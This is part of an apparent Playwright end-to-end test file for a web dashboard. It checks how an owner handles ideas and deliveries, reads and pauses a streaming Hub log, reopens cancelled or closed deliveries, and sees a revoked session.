  await page.locator("section", { has: page.getByRole("heading", { name: "Notebook", exact: true }) }).getByText("Mine.\nIts tests need Go 1.27.").waitFor({ timeout: 5_000 });
  await page.getByRole("article").filter({ hasText: "Lines <b>are</b> text." }).getByRole("button", { name: "No", exact: true }).click();
  await page.getByText("Lines that a look suggests").waitFor({ state: "detached", timeout: 5_000 });

  await page.goto(`${url}/#`);
  await page.getByRole("link", { name: "4 ideas" }).click();
  await focused("h1", "What could be done next?");
  await fits("the ideas");
  const ideas = () => page.evaluate(async () => (await (await fetch("/v1/ideas")).json()) as IdeaList);
  assert.deepEqual((await ideas()).open.map((i) => i.title), ["fix: the order", "docs: how to start", "fix: a hole", "Faster lists"]);

  await page.getByRole("link", { name: "fix: a hole" }).click();
  await shows("It cannot start now: it names a weakness");
  assert.equal(await page.getByRole("button", { name: "Do this" }).count(), 0);
  await page.getByRole("button", { name: "No", exact: true }).click();
  await focused("#reason", "");
  await page.locator("#reason").fill("I fix it myself.");
  await fits("an idea that the owner declines");
  await page.getByRole("button", { name: "Say no" }).click();
  await shows("Declined: I fix it myself.");
  await page.getByRole("link", { name: "Ideas" }).click();

  // What the owner reads stays when the chief writes another text meanwhile, and they cannot pick the old one.
  await page.getByRole("link", { name: "fix: the order" }).click();
  await focused("h1", "fix: the order");
  assert.deepEqual(await page.locator("section li a").evaluateAll((all) => all.map((a) => [a.textContent, (a as HTMLAnchorElement).href])), [
    ["web/src/a b.ts:3", `https://github.com/acme/web/blob/${"a".repeat(40)}/web/src/a%20b.ts#L3`],
    ["#41", "https://github.com/acme/web/issues/41"],
  ]);
  await fits("an idea");
  const first = (await ideas()).open[0]!.id;
  const changed = await fetch(`${url}/v1/ideas/${first}`, { method: "POST", headers: { Authorization: `Bearer ${chief}`, "Content-Type": "application/json" }, body: JSON.stringify({ changeId: ulid(Date.now()), text: "Sort once." }) });
  assert.equal(changed.status, 200, await changed.text());
  await shows("The idea has another text since you opened it.");
  assert.deepEqual([await page.locator("#text").inputValue(), await page.getByRole("button", { name: "Do this" }).isDisabled()], ["Do it: fix: the order.", true]);
  await page.getByRole("button", { name: "Show the new text" }).click();
  await focused("#title", "");
  assert.equal(await page.locator("#text").inputValue(), "Sort once.");
  await page.locator("#text").fill("Sort once, and test it.");
  await page.getByRole("button", { name: "Do this" }).click();
  await page.getByRole("link", { name: "Open its delivery" }).click();
  await focused("h1", "fix: the order");
  await page.getByText("The issue, as ann approved it").click();
  await shows("Sort once, and test it.");

  // One that names an issue starts as that issue, after the owner has read it.
  await page.goto(`${url}/#ideas`);
  await page.getByRole("link", { name: "Faster lists" }).click();
  await shows("The lists are slow.");
  await page.getByRole("button", { name: "Start this" }).click();
  await page.getByRole("link", { name: "Open its delivery" }).waitFor({ timeout: 5_000 });

  await page.goto(`${url}/#ideas`);
  await page.getByRole("link", { name: "docs: how to start" }).click();
  await page.getByRole("button", { name: "Later" }).click();
  await page.getByRole("button", { name: "Put it back on the list" }).click();
  await page.getByRole("button", { name: "Later" }).waitFor({ timeout: 5_000 });
  assert.deepEqual(await ideas().then((l) => [l.open.map((i) => i.title), l.decided.map((i) => i.state).sort()]), [["docs: how to start"], ["declined", "picked", "picked"]]);
  for (const [, d] of (await page.evaluate(async () => (await (await fetch("/v1/deliveries")).json()) as { deliveries?: { issue: number; title: string; status: { state: string } }[] })).deliveries?.entries() ?? []) {
    if (d.title === "fix: the order" || d.title === "Faster lists") stored.set(d.issue, { title: d.title, state: d.status.state });
  }
  await devtools.detach();
  await page.goto(`${url}/#`);
  await shows("1 idea");
});

test("the owner reads the log of the Hub, and pauses it", async () => {
  const log = page.getByLabel("Log lines");
  const order = async (...words: string[]) => {
    const text = (await log.textContent())!;
    const at = words.map((w) => text.indexOf(w));
    assert.ok(at.every((n, i) => n >= 0 && (i === 0 || n > at[i - 1]!)), `${words} in ${text}`);
  };
  // On a phone, as the test of the other pages: a finger needs 44 px.
  const devtools = await page.context().newCDPSession(page);
  await devtools.send("Emulation.setTouchEmulationEnabled", { enabled: true, maxTouchPoints: 5 });
  await page.goto(`${url}/#`);
  await tell({ log: "the first line" });
  await page.getByRole("link", { name: "Hub log" }).click();
  await focused("h1", "Hub log");
  await shows("Streaming, newest line first.");
  await shows("the first line");
  await tell({ log: "the second line" });
  await shows("the second line");
  await order("the second line", "the first line");
  await fits("the log");

  // What comes while the page waits is there after it goes on, once.
  await page.getByRole("button", { name: "Pause" }).click();
  await shows("Paused");
  await tell({ log: "the third line" });
  await tell({ log: "the fourth line" });
  assert.doesNotMatch((await log.textContent())!, /the third line/);
  await page.getByRole("button", { name: "Resume" }).click();
  await shows("the fourth line");
  await order("the fourth line", "the third line", "the second line", "the first line");
  assert.equal((await log.textContent())!.split("the second line").length, 2);

  // The Hub starts again, with a new log: the page says that it is gone, and then has only the new lines.
  await tell({ stop: true });
  await shows("Disconnected from the Hub");
  await tell({ start: true });
  await tell({ log: "a line of the new log" });
  await page.clock.runFor(3_000);
  await shows("a line of the new log");
  assert.doesNotMatch((await log.textContent())!, /the first line/);

  await page.getByRole("link", { name: "All deliveries" }).click();
  await focused("h1", "Constellation");
  await devtools.detach(); // which ends what it has changed
  await same();
});

test("a cancelled or closed delivery is taken up again, a merged one is not", async () => {
  await page.evaluate(() => void (location.hash = ""));
  await shows("Start an issue");
  await deliver(91, "Merged one", "merged");
  await page.getByRole("link", { name: "Merged one" }).click();
  await page.getByRole("link", { name: "Merged one" }).waitFor({ state: "detached", timeout: 5_000 }); // the list is gone
  await page.locator("article.merged").waitFor({ timeout: 5_000 });
  assert.equal(await page.getByRole("button", { name: "Take it up again" }).count() + (await page.locator("textarea").count()), 0);
  await page.goBack();
  await deliver(92, "Closed one", "closed");
  await page.getByRole("link", { name: "Closed one" }).click();
  const take = page.getByRole("button", { name: "Take it up again" });
  await take.waitFor();
  assert.equal(await take.isDisabled(), true, "it needs a note");
  assert.equal(await page.getByRole("button", { name: "Send it back" }).count(), 0);
  await page.goBack();
  await deliver(93, "Cancelled one", "cancelled");
  await page.getByRole("link", { name: "Cancelled one" }).click();
  await take.waitFor();
  assert.equal(await take.isDisabled(), true, "it needs a note");
  await page.getByLabel("What must be done differently?").fill("Use <b>less</b> memory.");
  assert.equal(await take.isDisabled(), false);
  const sent: string[] = [];
  await page.route("**/reopen", (route) => {
    sent.push(route.request().postData()!);
    return route.continue();
  });
  await take.click();
  await shows("Next: asked for: Use <b>less</b> memory.");
  assert.match(sent[0]!, /^\{"note":"Use <b>less<\/b> memory\.","changeId":"[0-9A-Z]{26}"\}$/);
  await page.locator("article.checking").waitFor({ timeout: 5_000 });
  assert.equal(await take.count(), 0);
  stored.set(93, { title: "Cancelled one", state: "checking" });
  await page.unroute("**/reopen");
  await page.goBack();
  await page.getByRole("link", { name: "Cancelled one" }).waitFor();
  await same();
});

test("a session that was ended shows nothing", async () => {
  await tell({ revoke: true });
  await page.clock.runFor(31_000);
  await shows("This browser is not paired");
  assert.equal(await page.locator("article").count(), 0);
  assert.deepEqual(problems, []);
});
